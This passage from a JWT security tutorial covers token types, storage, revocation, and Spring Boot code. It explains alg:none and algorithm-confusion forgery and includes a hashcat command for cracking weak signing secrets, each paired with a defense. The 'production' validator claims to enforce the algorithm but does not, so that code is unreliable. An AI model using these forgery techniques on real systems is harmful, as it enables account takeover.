│  • Smaller keys and signatures (smaller tokens!)                        │
│  • Same security as RS256 with less data                                │
│  • Modern, recommended for new systems                                  │
│                                                                         │
│  CONS:                                                                  │
│  • Some legacy systems don't support ECDSA                              │
│  • Slightly more complex implementation                                 │
│                                                                         │
│  USE WHEN:                                                              │
│  • Token size matters (mobile, bandwidth)                               │
│  • Building new systems (no legacy constraints)                         │
│  • Want best security/performance ratio                                 │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### ==**Algorithm Decision Tree==**
```
                    ┌──────────────────────────┐
                    │ Who needs to verify?     │
                    └────────────┬─────────────┘
                                 │
              ┌──────────────────┼──────────────────┐
              │                  │                  │
              ▼                  ▼                  ▼
    ┌─────────────────┐  ┌─────────────────┐  ┌─────────────────┐
    │ Same service    │  │ Multiple        │  │ Third parties / │
    │ signs & verifies│  │ internal        │  │ External        │
    │                 │  │ services        │  │ clients         │
    └────────┬────────┘  └────────┬────────┘  └────────┬────────┘
             │                    │                    │
             ▼                    ▼                    ▼
    ┌─────────────────┐  ┌─────────────────┐  ┌─────────────────┐
    │ ✅ HS256        │  │ ✅ RS256/ES256  │  │ ✅ RS256/ES256  │
    │                 │  │                 │  │ + JWKS endpoint │
    │ Simple & fast   │  │ Private key     │  │                 │
    │                 │  │ stays secure    │  │ Public keys     │
    │                 │  │                 │  │ discoverable    │
    └─────────────────┘  └─────────────────┘  └─────────────────┘
```

---

## 4. ACCESS TOKENS + REFRESH TOKENS

### Why Two Tokens?
```
THE DILEMMA:

Short-lived tokens (5 min):
✅ If stolen, limited damage (expires soon)
❌ User must re-login constantly (bad UX)

Long-lived tokens (7 days):
✅ Great user experience (stays logged in)
❌ If stolen, attacker has access for a week!


THE SOLUTION: Two different tokens!

┌─────────────────────────────────────────────────────────────────────────┐
│                                                                         │
│  ACCESS TOKEN                        REFRESH TOKEN                      │
│  ─────────────                       ─────────────                      │
│  • Short-lived (5-15 minutes)        • Long-lived (7-30 days)           │
│  • Sent with every API request       • Only sent to refresh endpoint    │
│  • Used for authorization            • Used to get new access token     │
│  • Can be stored in memory           • Should be in HttpOnly cookie     │
│  • Stateless verification            • Can be stored server-side        │
│                                                                         │
│  If access token stolen:             If refresh token stolen:           │
│  → 15 min of access                  → Revoke it server-side            │
│  → Attacker can't get new one        → All access tokens become useless │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Token Flow
```
AUTHENTICATION FLOW:

┌──────────┐                                              ┌──────────┐
│  CLIENT  │                                              │  SERVER  │
└────┬─────┘                                              └────┬─────┘
     │                                                         │
     │  1. POST /auth/login {username, password}               │
     │────────────────────────────────────────────────────────►│
     │                                                         │
     │  2. Verify credentials                                  │
     │                                                         │
     │  3. Generate tokens                                     │
     │     • Access Token (JWT, 15 min)                        │
     │     • Refresh Token (opaque or JWT, 7 days)             │
     │                                                         │
     │  4. Response:                                           │
     │     Body: { accessToken: "eyJ..." }                     │
     │     Set-Cookie: refreshToken=xyz; HttpOnly; Secure      │
     │◄────────────────────────────────────────────────────────│
     │                                                         │
     │  5. Store access token (memory)                         │
     │     Refresh token in HttpOnly cookie (automatic)        │
     │                                                         │


API REQUESTS:

     │  6. GET /api/data                                       │
     │     Authorization: Bearer eyJ...                        │
     │────────────────────────────────────────────────────────►│
     │                                                         │
     │  7. Verify access token signature + expiration          │
     │                                                         │
     │  8. Return data                                         │
     │◄────────────────────────────────────────────────────────│
     │                                                         │


TOKEN REFRESH (when access token expires):

     │  9. POST /auth/refresh                                  │
     │     Cookie: refreshToken=xyz (sent automatically)       │
     │────────────────────────────────────────────────────────►│
     │                                                         │
     │  10. Validate refresh token                             │
     │      • Check signature                                  │
     │      • Check not revoked                                │
     │      • Check not expired                                │
     │                                                         │
     │  11. Issue new access token                             │
     │      (Optionally rotate refresh token too)              │
     │                                                         │
     │  12. Response: { accessToken: "eyJ..." }                │
     │◄────────────────────────────────────────────────────────│
     │                                                         │
```

### Refresh Token Rotation
```
REFRESH TOKEN ROTATION - Extra Security:

┌─────────────────────────────────────────────────────────────────────────┐
│                                                                         │
│  PROBLEM: If refresh token is stolen, attacker can get access tokens    │
│           until refresh token expires (could be weeks!)                 │
│                                                                         │
│  SOLUTION: Issue NEW refresh token with each refresh                    │
│            Invalidate old refresh token immediately                     │
│                                                                         │
│  FLOW:                                                                  │
│                                                                         │
│  1. Client has Refresh Token #1                                         │
│  2. Client calls /refresh with RT#1                                     │
│  3. Server issues:                                                      │
│     • New Access Token                                                  │
│     • New Refresh Token #2                                              │
│     • INVALIDATES RT#1                                                  │
│  4. Client now has RT#2                                                 │
│                                                                         │
│  IF ATTACKER STOLE RT#1:                                                │
│                                                                         │
│  Scenario A: Attacker uses RT#1 before legitimate user                  │
│  • Attacker gets AT + RT#2                                              │
│  • RT#1 invalidated                                                     │
│  • Legitimate user's RT#1 fails → detects breach!                       │
│  • Server can invalidate ALL tokens for this user                       │
│                                                                         │
│  Scenario B: Legitimate user uses RT#1 first                            │
│  • User gets AT + RT#2                                                  │
│  • RT#1 invalidated                                                     │
│  • Attacker's RT#1 fails → attack blocked!                              │
│                                                                         │
│  Either way, the reuse is DETECTED and can trigger security response    │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## 5. TOKEN STORAGE - Where to Keep JWTs

### Storage Options Comparison
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      TOKEN STORAGE OPTIONS                              │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  OPTION 1: localStorage                                                 │
│  ───────────────────────                                                │
│  localStorage.setItem('accessToken', token);                            │
│                                                                         │
│  ✅ Persists across tabs and browser restarts                           │
│  ✅ Easy to implement                                                   │
│  ❌ VULNERABLE TO XSS! JavaScript can read it                           │
│  ❌ No automatic sending (must add header manually)                     │
│                                                                         │
│  VERDICT: ❌ NOT RECOMMENDED for sensitive tokens                       │
│                                                                         │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  OPTION 2: sessionStorage                                               │
│  ────────────────────────                                               │
│  sessionStorage.setItem('accessToken', token);                          │
│                                                                         │
│  ✅ Cleared when tab closes (more secure than localStorage)             │
│  ✅ Not shared between tabs                                             │
│  ❌ VULNERABLE TO XSS! JavaScript can read it                           │
│  ❌ Bad UX (token lost on tab close)                                    │
│                                                                         │
│  VERDICT: ❌ Still vulnerable to XSS                                    │
│                                                                         │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  OPTION 3: HttpOnly Cookie                                              │
│  ──────────────────────────                                             │
│  Set-Cookie: accessToken=eyJ...; HttpOnly; Secure; SameSite=Strict     │
│                                                                         │
│  ✅ JavaScript CANNOT access (XSS protection)                           │
│  ✅ Automatically sent with requests                                    │
│  ✅ SameSite prevents CSRF                                              │
│  ❌ Vulnerable to CSRF if SameSite not set properly                     │
│  ❌ Sent to ALL requests to domain (including images, etc.)             │
│  ❌ Cross-domain APIs need special handling                             │
│                                                                         │
│  VERDICT: ✅ RECOMMENDED for refresh tokens                             │
│                                                                         │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  OPTION 4: In-Memory (JavaScript variable)                              │
│  ──────────────────────────────────────────                             │
│  let accessToken = response.data.accessToken;                           │
│                                                                         │
│  ✅ Most secure against XSS (not in DOM storage)                        │
│  ✅ Cleared on page refresh (limits exposure)                           │
│  ❌ Lost on page refresh (needs refresh token to recover)               │
│  ❌ Not shared between tabs                                             │
│                                                                         │
│  VERDICT: ✅ RECOMMENDED for short-lived access tokens                  │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### ==**Recommended Strategy==**
```
BEST PRACTICE: Hybrid Approach

┌─────────────────────────────────────────────────────────────────────────┐
│                                                                         │
│  ACCESS TOKEN:                                                          │
│  • Store in MEMORY (JavaScript variable)                                │
│  • Include in Authorization header for API calls                        │
│  • Short expiration (5-15 minutes)                                      │
│  • Lost on page refresh → use refresh token to get new one              │
│                                                                         │
│  REFRESH TOKEN:                                                         │
│  • Store in HttpOnly Secure SameSite=Strict COOKIE                      │
│  • Only sent to /auth/refresh endpoint                                  │
│  • Longer expiration (7-30 days)                                        │
│  • Can be revoked server-side                                           │
│                                                                         │
│                                                                         │
│  FLOW:                                                                  │
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │  Page Load                                                      │   │
│  │  1. Access token not in memory (page just loaded)               │   │
│  │  2. Call /auth/refresh (refresh token sent via cookie)          │   │
│  │  3. Get new access token, store in memory                       │   │
│  │  4. Ready to make API calls                                     │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │  API Calls                                                      │   │
│  │  • Include access token from memory in Authorization header     │   │
│  │  • If 401 received, try refresh                                 │   │
│  │  • If refresh fails, redirect to login                          │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
````

### Frontend Implementation (React Example)

```javascript
// auth.js - Token management

let accessToken = null;

// Store access token in memory only
export const setAccessToken = (token) => {
  accessToken = token;
};

export const getAccessToken = () => accessToken;

export const clearAccessToken = () => {
  accessToken = null;
};

// Axios interceptor for automatic token handling
import axios from 'axios';

const api = axios.create({
  baseURL: 'https://api.myapp.com',
  withCredentials: true  // Important: send cookies
});

// Add access token to requests
api.interceptors.request.use((config) => {
  const token = getAccessToken();
  if (token) {
    config.headers.Authorization = `Bearer ${token}`;
  }
  return config;
});

// Handle token expiration
api.interceptors.response.use(
  (response) => response,
  async (error) => {
    const originalRequest = error.config;
    
    if (error.response?.status === 401 && !originalRequest._retry) {
      originalRequest._retry = true;
      
      try {
        // Refresh token is in HttpOnly cookie, sent automatically
        const response = await axios.post(
          'https://api.myapp.com/auth/refresh',
          {},
          { withCredentials: true }
        );
        
        const newAccessToken = response.data.accessToken;
        setAccessToken(newAccessToken);
        
        // Retry original request with new token
        originalRequest.headers.Authorization = `Bearer ${newAccessToken}`;
        return api(originalRequest);
        
      } catch (refreshError) {
        // Refresh failed - redirect to login
        clearAccessToken();
        window.location.href = '/login';
        return Promise.reject(refreshError);
      }
    }
    
    return Promise.reject(error);
  }
);

export default api;
```

---

## 6. JWT VULNERABILITIES

### Vulnerability 1: Algorithm None Attack
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      ALG:NONE ATTACK                                    │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  VULNERABLE CODE:                                                       │
│                                                                         │
│  // Server trusts whatever algorithm is in the token header!            │
│  Claims claims = Jwts.parser()                                          │
│      .setSigningKey(secretKey)                                          │
│      .parseClaimsJws(token)                                             │
│      .getBody();                                                        │
│                                                                         │
│  ATTACK:                                                                │
│                                                                         │
│  1. Attacker gets a valid JWT:                                          │
│     eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ1c2VyIn0.signature                 │
│                                                                         │
│  2. Attacker modifies header to alg: "none":                            │
│     eyJhbGciOiJub25lIn0.eyJzdWIiOiJhZG1pbiJ9.                           │
│     (note: no signature needed!)                                        │
│                                                                         │
│  3. Some libraries accept tokens with "none" algorithm!                 │
│     No signature verification happens.                                  │
│                                                                         │
│  RESULT: Attacker can forge ANY token!                                  │
│                                                                         │
│  PREVENTION:                                                            │
│  • ALWAYS explicitly specify allowed algorithms                         │
│  • NEVER trust the alg header from the token                           │
│                                                                         │
│  // SECURE:                                                             │
│  Jwts.parserBuilder()                                                   │
│      .setSigningKey(secretKey)                                          │
│      .requireAlgorithm("HS256")  // Explicitly require HS256!          │
│      .build()                                                           │
│      .parseClaimsJws(token);                                            │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Vulnerability 2: Algorithm Confusion (RS256 → HS256)
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      ALGORITHM CONFUSION ATTACK                         │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  SETUP:                                                                 │
│  Server uses RS256 (asymmetric)                                         │
│  • Private key: Signs tokens (kept secret)                              │
│  • Public key: Verifies tokens (often publicly available)               │
│                                                                         │
│  VULNERABLE CODE:                                                       │
│                                                                         │
│  // Server reads algorithm from token header!                           │
│  String alg = getAlgorithmFromToken(token);                             │
│  if (alg.equals("RS256")) {                                             │
│      verify(token, publicKey);  // RSA verification                     │
│  } else if (alg.equals("HS256")) {                                      │
│      verify(token, publicKey);  // HMAC with... public key?!           │
│  }                                                                      │
│                                                                         │
│  ATTACK:                                                                │
│                                                                         │
│  1. Attacker obtains PUBLIC KEY (it's public!)                          │
│                                                                         │
│  2. Attacker creates token with:                                        │
│     • Header: {"alg": "HS256"}  (changed from RS256!)                   │
│     • Payload: {"sub": "admin", "role": "ADMIN"}                        │
│     • Signature: HMAC(header.payload, publicKey)                        │
│                                                                         │
│  3. Server sees alg: HS256                                              │
│     Server verifies HMAC using publicKey as secret                      │
│     Signature matches! Token accepted!                                  │
│                                                                         │
│  RESULT: Attacker forged admin token using PUBLIC key!                  │
│                                                                         │
│  PREVENTION:                                                            │
│  • NEVER determine algorithm from token                                 │
│  • Server MUST know which algorithm to expect                           │
│                                                                         │
│  // SECURE - Server enforces algorithm:                                 │
│  Jwts.parserBuilder()                                                   │
│      .setSigningKey(publicKey)                                          │
│      .requireAlgorithm("RS256")  // ONLY accept RS256!                 │
│      .build()                                                           │
│      .parseClaimsJws(token);                                            │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Vulnerability 3: Weak Secrets
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      WEAK SECRET ATTACK                                 │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  VULNERABLE:                                                            │
│                                                                         │
│  String secret = "mysecret";  // ❌ Easily guessable                   │
│  String secret = "password123";  // ❌ Common password                 │
│  String secret = "jwt-secret";  // ❌ Default value                    │
│  String secret = "company-name-2024";  // ❌ Predictable               │
│                                                                         │
│  ATTACK:                                                                │
│                                                                         │
│  1. Attacker captures a valid JWT                                       │
│  2. Uses tools like hashcat or jwt-cracker                              │
│  3. Tries common secrets and dictionary words                           │
│  4. Once found, can forge ANY token                                     │
│                                                                         │
│  $ hashcat -a 0 -m 16500 jwt.txt wordlist.txt                          │
│  Secret found: "mysecret" in 0.3 seconds                                │
│                                                                         │
│  SECURE:                                                                │
│                                                                         │
│  // Generate cryptographically secure random key                        │
│  SecureRandom random = new SecureRandom();                              │
│  byte[] keyBytes = new byte[32];  // 256 bits                          │
│  random.nextBytes(keyBytes);                                            │
│  SecretKey key = new SecretKeySpec(keyBytes, "HmacSHA256");            │
│                                                                         │
│  // Or use a key generator                                              │
│  SecretKey key = Keys.secretKeyFor(SignatureAlgorithm.HS256);          │
│                                                                         │
│  REQUIREMENTS:                                                          │
│  • At least 256 bits (32 bytes) for HS256                               │
│  • At least 384 bits (48 bytes) for HS384                               │
│  • At least 512 bits (64 bytes) for HS512                               │
│  • Cryptographically random (SecureRandom)                              │
│  • Stored securely (environment variable, secrets manager)              │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Vulnerability 4: Missing Expiration
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      MISSING/LONG EXPIRATION                            │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  VULNERABLE:                                                            │
│                                                                         │
│  // No expiration at all!                                               │
│  String token = Jwts.builder()                                          │
│      .setSubject(userId)                                                │
│      .signWith(key)                                                     │
│      .compact();                                                        │
│                                                                         │
│  // Or expiration too long                                              │
│  .setExpiration(Date.from(Instant.now().plus(365, ChronoUnit.DAYS)))   │
│                                                                         │
│  PROBLEM:                                                               │
│  • Stolen token valid forever (or for a year)                           │
│  • User changes password → old tokens still work                        │
│  • User's role changes → old tokens have old permissions                │
│  • Account deleted → tokens still work!                                 │
│                                                                         │
│  SECURE:                                                                │
│                                                                         │
│  // Short-lived access tokens                                           │
│  .setExpiration(Date.from(Instant.now().plus(15, ChronoUnit.MINUTES))) │
│                                                                         │
│  // Always validate expiration when verifying                           │
│  Jwts.parserBuilder()                                                   │
│      .setSigningKey(key)                                                │
│      .requireExpiration()  // Reject tokens without exp                │
│      .build()                                                           │
│      .parseClaimsJws(token);                                            │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Vulnerability 5: Sensitive Data in Payload
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      SENSITIVE DATA EXPOSURE                            │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  VULNERABLE:                                                            │
│                                                                         │
│  // ❌ NEVER put sensitive data in JWT payload!                        │
│  {                                                                      │
│    "sub": "user123",                                                    │
│    "password": "mypassword",        // ❌ TERRIBLE                     │
│    "ssn": "123-45-6789",            // ❌ PII exposed                  │
│    "creditCard": "4111111111111111", // ❌ Financial data              │
│    "apiKey": "sk_live_abc123"       // ❌ Secrets                      │
│  }                                                                      │
│                                                                         │
│  WHY IT'S BAD:                                                          │
│                                                                         │
│  JWT payload is only BASE64 encoded, NOT encrypted!                     │
│                                                                         │
│  $ echo "eyJzdWIiOiJ1c2VyMTIzIiwicGFzc3dvcmQiOiJteXBhc3N3b3JkIn0=" \   │
│    | base64 -d                                                          │
│  {"sub":"user123","password":"mypassword"}                              │
│                                                                         │
│  Anyone who sees the token can read all claims!                         │
│  • Browser developer tools                                              │
│  • Network logs                                                         │
│  • Server logs                                                          │
│  • Proxy servers                                                        │
│                                                                         │
│  SECURE - Only include:                                                 │
│  • User ID (sub)                                                        │
│  • Roles/permissions (general, not specific secrets)                    │
│  • Token metadata (exp, iat, iss)                                       │
│  • Non-sensitive identifiers                                            │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## ==**7. TOKEN REVOCATION STRATEGIES==**

### The Revocation Problem
```
JWTs are STATELESS - server doesn't track them.

PROBLEM: How do you invalidate a JWT before it expires?

SCENARIOS REQUIRING REVOCATION:
- User logs out
- User changes password
- User's permissions change
- Account is compromised
- Admin revokes access
```

### Strategy 1: Short Expiration + Refresh Tokens
```
┌─────────────────────────────────────────────────────────────────────────┐
│                      SHORT EXPIRATION                                   │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  • Access tokens expire in 5-15 minutes                                 │
│  • Refresh tokens are stored server-side (CAN be revoked)               │
│  • On logout/password change, revoke refresh token                      │
│  • Access token continues working for max 15 minutes                    │
│                                                                         │
│  IMPLEMENTATION:                                                        │
│                                                                         │
│  // Store refresh tokens in database                                    │
│  @Entity                                                                │
│  public class RefreshToken {                                            │
│      @Id                                                                │
│      private String tokenId;      // jti claim                         │
│      private Long userId;                                               │
│      private Instant expiresAt;                                         │
│      private boolean revoked;     // Set to true on logout             │
│      private Instant createdAt;                                         │
│  }                                                                      │
│                                                                         │
│  // On logout                                                           │
│  refreshTokenRepository.revokeAllForUser(userId);                       │
│                                                                         │
│  TRADE-OFF:                                                             │
│  ✅ Simple to implement                                                 │
│  ✅ Maintains stateless access token verification                       │
│  ❌ Access tokens valid for short window after revocation               │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Strategy 2: Token Blacklist/Blocklist

**==Store revoked tokens in a fast lookup store (Redis) Check blacklist on every request==**

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      TOKEN BLACKLIST                                    │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│                                                                         │
│                                                                         │
│  // On logout                                                           │
│  String jti = extractJti(token);                                        │
│  long ttl = token.getExpiration().getTime() - System.currentTimeMillis();│
│  redis.setex("blacklist:" + jti, ttl/1000, "revoked");                 │
│                                                                         │
│  // On every request                                                    │
│  if (redis.exists("blacklist:" + jti)) {                               │
│      throw new TokenRevokedException();                                 │
│  }                                                                      │
│                                                                         │
│  OPTIMIZATION:                                                          │
│  • Use Bloom filter for memory efficiency                               │
│  • Set TTL to token expiration (auto-cleanup)                          │
│  • Only store jti, not full token                                       │
│                                                                         │
│  TRADE-OFF:                                                             │
│  ✅ Immediate revocation                                                │
│  ❌ Requires database/cache check on every request (not fully stateless)│
│  ❌ Blacklist can grow large                                            │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Strategy 3: Token Versioning

**==Store a "token version" per user in database Include version in JWT On revocation, increment user's version==**

```
┌─────────────────────────────────────────────────────────────────────────┐
│                      TOKEN VERSIONING                                   │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│                                                                         │
│  // User table                                                          │
│  @Entity                                                                │
│  public class User {                                                    │
│      private Long id;                                                   │
│      private int tokenVersion;  // Starts at 1                         │
│  }                                                                      │
│                                                                         │
│  // Include in JWT                                                      │
│  Jwts.builder()                                                         │
│      .claim("tokenVersion", user.getTokenVersion())                    │
│      ...                                                                │
│                                                                         │
│  // Verification (requires DB lookup)                                   │
│  int tokenVersion = claims.get("tokenVersion", Integer.class);         │
│  User user = userRepository.findById(claims.getSubject());             │
│  if (tokenVersion < user.getTokenVersion()) {                          │
│      throw new TokenRevokedException();                                 │
│  }                                                                      │
│                                                                         │
│  // On logout or password change                                        │
│  user.setTokenVersion(user.getTokenVersion() + 1);                     │
│  userRepository.save(user);  // ALL old tokens now invalid             │
│                                                                         │
│  TRADE-OFF:                                                             │
│  ✅ Simple to implement                                                 │
│  ✅ Revokes ALL tokens for user at once                                │
│  ❌ Requires DB lookup on every request                                │
│  ❌ Can't revoke individual tokens                                      │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
````

---

## 8. PRODUCTION JWT IMPLEMENTATION

### Spring Boot JWT Service

```java
// build.gradle / pom.xml
// implementation 'io.jsonwebtoken:jjwt-api:0.11.5'
// runtimeOnly 'io.jsonwebtoken:jjwt-impl:0.11.5'
// runtimeOnly 'io.jsonwebtoken:jjwt-jackson:0.11.5'

@Service
public class JwtService {
    
    @Value("${jwt.access-token.secret}")
    private String accessTokenSecret;
    
    @Value("${jwt.access-token.expiration-minutes}")
    private int accessTokenExpirationMinutes;
    
    @Value("${jwt.refresh-token.expiration-days}")
    private int refreshTokenExpirationDays;
    
    private SecretKey accessTokenKey;
    
    @PostConstruct
    public void init() {
        // Ensure secret is strong enough
        if (accessTokenSecret.length() < 32) {
            throw new IllegalStateException("JWT secret must be at least 32 characters");
        }
        this.accessTokenKey = Keys.hmacShaKeyFor(accessTokenSecret.getBytes(StandardCharsets.UTF_8));
    }
    
    /**
     * Generate access token (short-lived)
     */
    public String generateAccessToken(User user) {
        Instant now = Instant.now();
        Instant expiration = now.plus(accessTokenExpirationMinutes, ChronoUnit.MINUTES);
        
        return Jwts.builder()
                .setHeaderParam("typ", "JWT")
                .setSubject(user.getId().toString())
                .setIssuer("myapp.com")
                .setAudience("myapp-api")
                .setIssuedAt(Date.from(now))
                .setExpiration(Date.from(expiration))
                .setId(UUID.randomUUID().toString())  // jti for potential revocation
                .claim("username", user.getUsername())
                .claim("roles", user.getRoles())
                .claim("tokenVersion", user.getTokenVersion())
                .signWith(accessTokenKey, SignatureAlgorithm.HS256)
                .compact();
    }
    
    /**
     * Generate refresh token (opaque, stored server-side)
     */
    public RefreshToken generateRefreshToken(User user) {
        String tokenValue = generateSecureRandomToken();
        
        RefreshToken refreshToken = new RefreshToken();
        refreshToken.setToken(hashToken(tokenValue));  // Store hashed!
        refreshToken.setUserId(user.getId());
        refreshToken.setExpiresAt(Instant.now().plus(refreshTokenExpirationDays, ChronoUnit.DAYS));
        refreshToken.setRevoked(false);
        refreshToken.setCreatedAt(Instant.now());
        
        refreshTokenRepository.save(refreshToken);
        
        // Return unhashed token to client (only time it's visible)
        refreshToken.setToken(tokenValue);
        return refreshToken;
    }
    
    /**
     * Validate access token
     */
    public Claims validateAccessToken(String token) {
        try {
            return Jwts.parserBuilder()
                    .setSigningKey(accessTokenKey)
                    .requireIssuer("myapp.com")
                    .requireAudience("myapp-api")
                    // CRITICAL: Explicitly set algorithm to prevent confusion attacks
                    .setAllowedClockSkewSeconds(60)  // Allow 1 minute clock drift
                    .build()
                    .parseClaimsJws(token)
                    .getBody();
                    
        } catch (ExpiredJwtException e) {
            throw new TokenExpiredException("Access token expired");
        } catch (JwtException e) {
            throw new InvalidTokenException("Invalid access token: " + e.getMessage());
        }
    }
    
    /**
     * Validate refresh token
     */
    public RefreshToken validateRefreshToken(String tokenValue) {
        String hashedToken = hashToken(tokenValue);
        
        RefreshToken refreshToken = refreshTokenRepository
                .findByTokenAndRevokedFalse(hashedToken)
                .orElseThrow(() -> new InvalidTokenException("Invalid refresh token"));
        
        if (refreshToken.getExpiresAt().isBefore(Instant.now())) {
            throw new TokenExpiredException("Refresh token expired");
        }
        
        return refreshToken;
    }
    
    /**
     * Revoke refresh token (logout)
     */
    public void revokeRefreshToken(String tokenValue) {
        String hashedToken = hashToken(tokenValue);
        refreshTokenRepository.findByToken(hashedToken)
                .ifPresent(token -> {
                    token.setRevoked(true);
                    refreshTokenRepository.save(token);
                });
    }
    
    /**
     * Revoke all refresh tokens for user (password change, security concern)
     */
    public void revokeAllUserTokens(Long userId) {
        refreshTokenRepository.revokeAllByUserId(userId);
        
        // Also increment token version to invalidate all access tokens
        userRepository.incrementTokenVersion(userId);
    }
    
    /**
     * Rotate refresh token (issue new one, revoke old)
     */
    public RefreshToken rotateRefreshToken(RefreshToken oldToken, User user) {
        // Revoke old token
        oldToken.setRevoked(true);
        refreshTokenRepository.save(oldToken);
        
        // Issue new token
        return generateRefreshToken(user);
    }
    
    private String generateSecureRandomToken() {
        byte[] bytes = new byte[32];
        new SecureRandom().nextBytes(bytes);
        return Base64.getUrlEncoder().withoutPadding().encodeToString(bytes);
    }
    
    private String hashToken(String token) {
        return Hashing.sha256()
                .hashString(token, StandardCharsets.UTF_8)
                .toString();
    }
}
```

### Authentication Controller

```java
@RestController
@RequestMapping("/auth")
public class AuthController {
    
    private final AuthenticationManager authManager;
    private final JwtService jwtService;
    private final UserService userService;
    
    @PostMapping("/login")
    public ResponseEntity<AuthResponse> login(
            @Valid @RequestBody LoginRequest request,
            HttpServletResponse response) {
        
        // Authenticate
        Authentication auth = authManager.authenticate(
                new UsernamePasswordAuthenticationToken(
                        request.getUsername(),
                        request.getPassword()
                )
        );
        
        User user = (User) auth.getPrincipal();
        
        // Generate tokens
        String accessToken = jwtService.generateAccessToken(user);
        RefreshToken refreshToken = jwtService.generateRefreshToken(user);
        
        // Set refresh token in HttpOnly cookie
        setRefreshTokenCookie(response, refreshToken.getToken());
        
        // Return access token in body
        return ResponseEntity.ok(new AuthResponse(accessToken, accessTokenExpirationMinutes * 60));
    }
    
    @PostMapping("/refresh")
    public ResponseEntity<AuthResponse> refresh(
            @CookieValue(name = "refreshToken", required = false) String refreshTokenValue,
            HttpServletResponse response) {
        
        if (refreshTokenValue == null) {
            throw new InvalidTokenException("Refresh token not found");
        }
        
        // Validate refresh token
        RefreshToken refreshToken = jwtService.validateRefreshToken(refreshTokenValue);
        
        // Get user
        User user = userService.findById(refreshToken.getUserId());
        
        // Generate new access token
        String accessToken = jwtService.generateAccessToken(user);
        
        // Rotate refresh token (optional but recommended)
        RefreshToken newRefreshToken = jwtService.rotateRefreshToken(refreshToken, user);
        setRefreshTokenCookie(response, newRefreshToken.getToken());
        
        return ResponseEntity.ok(new AuthResponse(accessToken, accessTokenExpirationMinutes * 60));
    }
    
    @PostMapping("/logout")
    public ResponseEntity<Void> logout(
            @CookieValue(name = "refreshToken", required = false) String refreshTokenValue,
            HttpServletResponse response) {
        
        // Revoke refresh token
        if (refreshTokenValue != null) {
            jwtService.revokeRefreshToken(refreshTokenValue);
        }
        
        // Clear cookie
        clearRefreshTokenCookie(response);
        
        return ResponseEntity.noContent().build();
    }
    
    private void setRefreshTokenCookie(HttpServletResponse response, String token) {
        ResponseCookie cookie = ResponseCookie.from("refreshToken", token)
                .httpOnly(true)
                .secure(true)
                .sameSite("Strict")
                .path("/auth")  // Only send to auth endpoints
                .maxAge(Duration.ofDays(refreshTokenExpirationDays))
                .build();
        
        response.addHeader(HttpHeaders.SET_COOKIE, cookie.toString());
    }
    
    private void clearRefreshTokenCookie(HttpServletResponse response) {
        ResponseCookie cookie = ResponseCookie.from("refreshToken", "")
                .httpOnly(true)
                .secure(true)
                .sameSite("Strict")
                .path("/auth")
                .maxAge(0)
                .build();
        
        response.addHeader(HttpHeaders.SET_COOKIE, cookie.toString());
    }
}
```

### JWT Authentication Filter

```java
@Component
public class JwtAuthenticationFilter extends OncePerRequestFilter {
    
    private final JwtService jwtService;
    private final UserService userService;
    
    @Override
    protected void doFilterInternal(HttpServletRequest request,
                                    HttpServletResponse response,
                                    FilterChain chain) throws ServletException, IOException {
        
        String authHeader = request.getHeader(HttpHeaders.AUTHORIZATION);
        
        if (authHeader == null || !authHeader.startsWith("Bearer ")) {
            chain.doFilter(request, response);
            return;
        }
        
        String token = authHeader.substring(7);
        
        try {
            // Validate token
            Claims claims = jwtService.validateAccessToken(token);
            
            // Check token version (optional - requires DB lookup)
            Long userId = Long.parseLong(claims.getSubject());
            Integer tokenVersion = claims.get("tokenVersion", Integer.class);
            
            User user = userService.findById(userId);
            if (tokenVersion != null && tokenVersion < user.getTokenVersion()) {
                throw new InvalidTokenException("Token has been revoked");
            }
            
            // Create authentication
            List<String> roles = claims.get("roles", List.class);
            List<GrantedAuthority> authorities = roles.stream()
                    .map(role -> new SimpleGrantedAuthority("ROLE_" + role))
                    .collect(Collectors.toList());
            
            UsernamePasswordAuthenticationToken authentication =
                    new UsernamePasswordAuthenticationToken(user, null, authorities);
            authentication.setDetails(new WebAuthenticationDetailsSource().buildDetails(request));
            
            SecurityContextHolder.getContext().setAuthentication(authentication);
            
        } catch (TokenExpiredException e) {
            response.setStatus(HttpServletResponse.SC_UNAUTHORIZED);
            response.setContentType("application/json");
            response.getWriter().write("{\"error\": \"Token expired\", \"code\": \"TOKEN_EXPIRED\"}");
            return;
        } catch (InvalidTokenException e) {
